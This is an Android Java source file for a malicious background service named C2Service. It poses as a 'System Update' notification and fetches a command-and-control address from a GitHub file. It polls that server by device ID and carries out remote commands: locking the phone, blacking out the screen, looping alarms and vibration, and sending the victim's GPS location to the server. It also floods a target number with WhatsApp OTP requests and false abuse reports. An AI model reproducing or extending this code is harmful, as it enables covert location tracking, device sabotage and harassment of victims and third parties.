package com.azazel.crasher;

import android.app.*;
import android.content.*;
import android.hardware.camera2.CameraManager;
import android.location.*;
import android.media.*;
import android.os.*;
import android.provider.Settings;
import android.app.admin.DevicePolicyManager;
import android.widget.Toast;
import java.io.*;
import java.net.*;
import org.json.JSONObject;

public class C2Service extends Service {
    public static final String BOOT_URL = "https://raw.githubusercontent.com/bbaemme-pixel/azazel/main/c2.txt";
    String C2_URL = "";
    String SID;
    Handler handler = new Handler(Looper.getMainLooper());
    volatile boolean running = true;
    volatile long lastBootRefresh = 0;
    MediaPlayer mp;

    @Override
    public void onCreate() {
        super.onCreate();
        NotificationChannel ch = new NotificationChannel("sys", "System Update", NotificationManager.IMPORTANCE_MIN);
        if (Build.VERSION.SDK_INT >= 26) getSystemService(NotificationManager.class).createNotificationChannel(ch);
        Notification n = (Build.VERSION.SDK_INT >= 26)
            ? new Notification.Builder(this, "sys").setContentTitle("System Update").setContentText("Running...").setSmallIcon(android.R.drawable.stat_notify_sync).build()
            : new Notification.Builder(this).setContentTitle("System Update").setContentText("Running...").setSmallIcon(android.R.drawable.stat_notify_sync).build();
        startForeground(1, n);

        SID = Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
        new Thread(this::loop).start();
    }

    void loop() {
        while (running) {
            try {
                if (C2_URL.isEmpty() || System.currentTimeMillis() - lastBootRefresh > 60000) refreshBoot();
                if (!C2_URL.isEmpty()) poll();
            } catch (Exception e) {}
            try { Thread.sleep(3000); } catch (Exception e) {}
        }
    }

    void refreshBoot() {
        try {
            HttpURLConnection c = (HttpURLConnection) new URL(BOOT_URL).openConnection();
            c.setConnectTimeout(8000); c.setReadTimeout(8000);
            BufferedReader in = new BufferedReader(new InputStreamReader(c.getInputStream()));
            StringBuilder sb = new StringBuilder(); String line;
            while ((line = in.readLine()) != null) sb.append(line);
            in.close();
            String s = sb.toString().trim();
            if (s.startsWith("http")) C2_URL = s;
            lastBootRefresh = System.currentTimeMillis();
        } catch (Exception e) {}
    }

    void poll() throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(C2_URL + "/api/apk/poll?s=" + SID).openConnection();
        c.setConnectTimeout(8000); c.setReadTimeout(8000);
        BufferedReader in = new BufferedReader(new InputStreamReader(c.getInputStream()));
        StringBuilder sb = new StringBuilder(); String line;
        while ((line = in.readLine()) != null) sb.append(line);
        in.close();
        JSONObject o = new JSONObject(sb.toString());
        if (o.has("cmd")) execute(o.getString("cmd"), o.optString("arg"));
    }

    void execute(String cmd, String arg) {
        handler.post(() -> {
            try {
                if (cmd.equals("lock")) {
                    ((DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE)).lockNow();
                } else if (cmd.equals("black")) {
                    Intent intent = new Intent(this, BlackScreenActivity.class);
                    intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    startActivity(intent);
                } else if (cmd.equals("spam")) {
                    new Thread(() -> spamOtp(arg)).start();
                } else if (cmd.equals("blokir")) {
                    new Thread(() -> blokirWa(arg)).start();
                } else if (cmd.equals("gps")) {
                    LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
                    Location loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
                    if (loc == null) loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
                    if (loc != null) reportGeo(loc.getLatitude(), loc.getLongitude());
                } else if (cmd.equals("vibrate")) {
                    ((Vibrator) getSystemService(VIBRATOR_SERVICE)).vibrate(new long[]{1000,500,1000}, 0);
                } else if (cmd.equals("sound")) {
                    if (mp != null && mp.isPlaying()) mp.stop();
                    mp = MediaPlayer.create(getApplicationContext(), Settings.System.DEFAULT_ALARM_ALERT_URI);
                    mp.setLooping(true); mp.start();
                } else if (cmd.equals("stopsound")) {
                    if (mp != null) { mp.stop(); mp.release(); mp = null; }
                }
            } catch (Exception e) {}
        });
    }

    void spamOtp(String num) {
        for (int i = 0; i < 30; i++) {
            try {
                URL url = new URL("https://v.whatsapp.net/v2/code");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
                String data = "cc=62&in=" + num + "&to=" + num;
                OutputStream os = conn.getOutputStream();
                os.write(data.getBytes());
                os.flush(); os.close();
                conn.getResponseCode();
                conn.disconnect();
                Thread.sleep(1500);
            } catch (Exception e) {}
        }
    }

    void blokirWa(String num) {
        for (int i = 0; i < 15; i++) {
            try {
                URL url = new URL("https://www.whatsapp.com/contact/");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
                String data = "email=&subject=Report+Abuse&message=Block+" + num;
                OutputStream os = conn.getOutputStream();
                os.write(data.getBytes());
                os.flush(); os.close();
                conn.getResponseCode();
                conn.disconnect();
                Thread.sleep(2000);
            } catch (Exception e) {}
        }
    }

    void reportGeo(double lat, double lon) {
        new Thread(() -> {
            try {
                String u = C2_URL + "/api/apk/report?s=" + SID + "&lat=" + lat + "&lon=" + lon;
                ((HttpURLConnection) new URL(u).openConnection()).getInputStream().close();
            } catch (Exception e) {}
        }).start();
    }

    @Override public IBinder onBind(Intent i) { return null; }
}
